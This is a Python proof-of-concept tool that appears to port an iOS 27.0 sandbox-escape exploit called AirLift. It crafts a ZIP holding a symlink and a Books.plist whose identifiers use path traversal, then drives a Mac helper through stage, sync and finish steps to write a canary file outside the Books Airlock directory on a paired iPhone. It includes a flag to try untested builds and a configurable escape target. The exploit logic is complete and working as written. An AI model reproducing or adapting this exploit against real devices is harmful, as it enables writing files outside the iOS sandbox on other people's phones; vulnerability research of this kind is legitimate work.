#!/usr/bin/env python3
"""AirLift PoC host tool — port of 0xjohnnydev/airlift cleanroom/poc.py (MIT).

Upstream AirLift is an AirTraffic Books-sync sandbox escape on iOS 27.0 build
24A437. The Mac-side helper uses the private MobileDevice.framework and
AirTrafficHost.framework binaries, so the device run is macOS-only; the ZIP and
Books.plist generation plus the preflight/stage/sync/finish orchestration are
plain Python and work everywhere. Use --make-only on Linux to build the exact
staging inputs, or run --device on macOS with pocs/airlift/host built.

Source: https://github.com/0xjohnnydev/airlift (MIT, Copyright 2026 Johnny Franks)
"""

import argparse
import hashlib
import io
import json
import os
import plistlib
import posixpath
import platform
import secrets
import shutil
import stat
import struct
import subprocess
import tempfile
import zipfile
from pathlib import Path


HERE = Path(__file__).resolve().parent
REPO_ROOT = HERE.parent
AIRTRAFFIC_DIR = REPO_ROOT / "pocs" / "airlift"
HOST_BIN = AIRTRAFFIC_DIR / "host"
AIRLOCK = "/var/mobile/Media/Airlock/Book"
DEFAULT_TARGET = "/var/tmp"
RESULT_PREFIX = "AIRLIFT_RESULT="
TESTED_BUILDS = {("27.0", "24A437")}


def entry(name: str, mode: int) -> zipfile.ZipInfo:
    item = zipfile.ZipInfo(name)
    item.create_system = 3
    item.compress_type = zipfile.ZIP_STORED
    item.external_attr = mode << 16
    # StreamingZip reads the Unix mode from this Apple extra field.
    item.extra = struct.pack("<HHH", 0x5A53, 2, mode)
    return item


def make_archive(data: bytes) -> bytes:
    output = io.BytesIO()
    with zipfile.ZipFile(output, "w", allowZip64=False) as archive:
        archive.writestr(entry("META-INF/", stat.S_IFDIR | 0o755), b"")
        archive.writestr(
            entry("META-INF/com.apple.ZipMetadata.plist", stat.S_IFREG | 0o600),
            plistlib.dumps({"Version": 2}, fmt=plistlib.FMT_BINARY),
        )
        for path in ("a/", "a/b/", "a/b/c/", "var/", "var/tmp/"):
            archive.writestr(entry(path, stat.S_IFDIR | 0o755), b"")
        # Contained during extraction. Moving it to Media changes its base path.
        archive.writestr(entry("a/b/c/jump", stat.S_IFLNK | 0o777), b"../../../var/tmp")
        archive.writestr(entry("payload", stat.S_IFREG | 0o600), data)
    return output.getvalue()


def make_books(identifiers: list[str]) -> bytes:
    return plistlib.dumps(
        {"Books": [
            {"Persistent ID": value, "Item ID": str(index), "DSID": "1"}
            for index, value in enumerate(identifiers, 1)
        ]},
        fmt=plistlib.FMT_BINARY,
    )


def build_inputs(outdir: Path, target: str = DEFAULT_TARGET,
                 token: str | None = None) -> dict:
    """Write archive.zip, Books.plist and expected.bin into outdir."""
    token = token or secrets.token_hex(10)
    source, link, recovered = (
        f"cl-src-{token}", f"cl-link-{token}", f"cl-read-{token}")
    leaf = f"cl-canary-{token}.bin"
    canary = f"AirLift cleanroom proof {token} {secrets.token_hex(16)}\n".encode()
    identifiers = [
        f"../../{source}/a/b/c/jump",
        f"../../{source}/payload",
        posixpath.relpath(f"{target}/{leaf}", AIRLOCK),
    ]
    destinations = [link, f"{link}/{leaf}", recovered]

    outdir.mkdir(parents=True, exist_ok=True)
    (outdir / "archive.zip").write_bytes(make_archive(canary))
    (outdir / "Books.plist").write_bytes(make_books(identifiers))
    (outdir / "expected.bin").write_bytes(canary)
    result = {
        "ok": True,
        "mode": "make-only",
        "target": f"{target}/{leaf}",
        "token": token,
        "identifiers": identifiers,
        "destinations": destinations,
        "leaf": leaf,
        "canarySHA256": hashlib.sha256(canary).hexdigest(),
        "files": {
            "archive": str(outdir / "archive.zip"),
            "books": str(outdir / "Books.plist"),
            "expected": str(outdir / "expected.bin"),
        },
    }
    (outdir / "plan.json").write_text(
        json.dumps(result, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return result


def ensure_host() -> Path:
    if platform.system() != "Darwin":
        raise RuntimeError(
            "AirLift device run requires macOS (MobileDevice + AirTrafficHost "
            "private frameworks); use --make-only on this host")
    if not HOST_BIN.is_file():
        completed = subprocess.run(
            ["make", "-C", str(AIRTRAFFIC_DIR)],
            capture_output=True, text=True, timeout=120)
        if completed.returncode != 0 or not HOST_BIN.is_file():
            detail = completed.stderr.strip() or completed.stdout.strip() or "no output"
            raise RuntimeError(f"building pocs/airlift/host failed: {detail}")
    return HOST_BIN


def host(mode: str, device: str, *args: str, timeout: int = 50,
         allow_failure: bool = False, allow_untested: bool = False) -> dict:
    binary = ensure_host()
    command = [str(binary), mode, device, *args]
    env = os.environ.copy()
    if allow_untested:
        env["AIRLIFT_ALLOW_UNTESTED_BUILD"] = "1"
    completed = subprocess.run(
        command, capture_output=True, text=True, timeout=timeout, env=env)
    result = {}
    for line in reversed(completed.stderr.splitlines()):
        if not line.startswith(RESULT_PREFIX):
            continue
        try:
            parsed = json.loads(line[len(RESULT_PREFIX):])
        except json.JSONDecodeError:
            continue
        if isinstance(parsed, dict):
            result = parsed
            break
    if (completed.returncode != 0 or not result.get("ok")) and not (allow_failure and result):
        detail = result.get("error") or completed.stderr.strip() or "no result"
        raise RuntimeError(f"{mode} failed ({completed.returncode}): {detail}")
    return result


def run(device: str, target: str = DEFAULT_TARGET,
        allow_untested: bool = False) -> dict:
    token = secrets.token_hex(10)
    source, link, recovered = (
        f"cl-src-{token}", f"cl-link-{token}", f"cl-read-{token}")
    leaf = f"cl-canary-{token}.bin"
    canary = f"AirLift cleanroom proof {token} {secrets.token_hex(16)}\n".encode()
    identifiers = [
        f"../../{source}/a/b/c/jump",
        f"../../{source}/payload",
        posixpath.relpath(f"{target}/{leaf}", AIRLOCK),
    ]
    destinations = [link, f"{link}/{leaf}", recovered]

    work = Path(tempfile.mkdtemp(prefix="airlift-cleanroom-"))
    (work / "archive.zip").write_bytes(make_archive(canary))
    (work / "Books.plist").write_bytes(make_books(identifiers))
    (work / "expected.bin").write_bytes(canary)

    preflight = None
    staged = False
    sync_started = False
    sync_result = None
    finish = None
    error = None
    try:
        preflight = host("preflight", device, source, link, recovered,
                         allow_untested=allow_untested)
        host("stage", device, source, link, recovered,
             str(work / "archive.zip"), str(work / "Books.plist"),
             allow_untested=allow_untested)
        staged = True
        sync_started = True
        sync_args = [item for pair in zip(identifiers, destinations) for item in pair]
        sync_result = host("sync", device, *sync_args, timeout=105,
                           allow_untested=allow_untested)
    except (OSError, RuntimeError, subprocess.TimeoutExpired) as exc:
        error = str(exc)
    finally:
        if preflight is not None:
            try:
                finish = host(
                    "finish", device, source, link, recovered, leaf,
                    str(work / "expected.bin"),
                    str(int(preflight["booksExisted"])),
                    str(int(preflight["syncExisted"])),
                    str(int(preflight["databaseExisted"])),
                    str(int(sync_started)), timeout=65, allow_failure=True,
                    allow_untested=allow_untested,
                )
            except (OSError, RuntimeError, subprocess.TimeoutExpired) as exc:
                error = f"{error}; cleanup: {exc}" if error else f"cleanup: {exc}"

    proven = bool(staged and sync_result and
                  sync_result.get("fileCompleteCallsReturned") == 3 and
                  finish and finish.get("bytesMatch"))
    clean = bool(finish and finish.get("cleanupComplete"))
    result = {
        "ok": proven and clean and error is None,
        "device": device,
        "target": f"{target}/{leaf}",
        "canarySHA256": hashlib.sha256(canary).hexdigest(),
        "staged": staged,
        "sync": sync_result,
        "exactBytesRecovered": proven,
        "cleanupComplete": clean,
        "finish": finish,
    }
    if allow_untested:
        result["untestedBuildOverride"] = True
    if error:
        result["error"] = error
    if clean:
        shutil.rmtree(work)
    else:
        result["recoveryFiles"] = str(work)
    return result


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--device", help="UDID of a paired iPhone on USB (macOS host)")
    parser.add_argument("--make-only", metavar="DIR",
                        help="write archive.zip / Books.plist / expected.bin and exit")
    parser.add_argument("--target", default=DEFAULT_TARGET,
                        help=f"escape destination directory (default {DEFAULT_TARGET})")
    parser.add_argument("--allow-untested-build", action="store_true",
                        help="set AIRLIFT_ALLOW_UNTESTED_BUILD=1 (iOS 27.x builds other than 27.0/24A437)")
    args = parser.parse_args()

    try:
        if args.make_only:
            result = build_inputs(Path(args.make_only), args.target)
        elif args.device:
            result = run(args.device, args.target, args.allow_untested_build)
        else:
            parser.error("--device or --make-only is required")
    except Exception as exc:
        result = {"ok": False, "error": str(exc)}
    print(json.dumps(result, indent=2, sort_keys=True))
    return 0 if result.get("ok") else 1


if __name__ == "__main__":
    raise SystemExit(main())
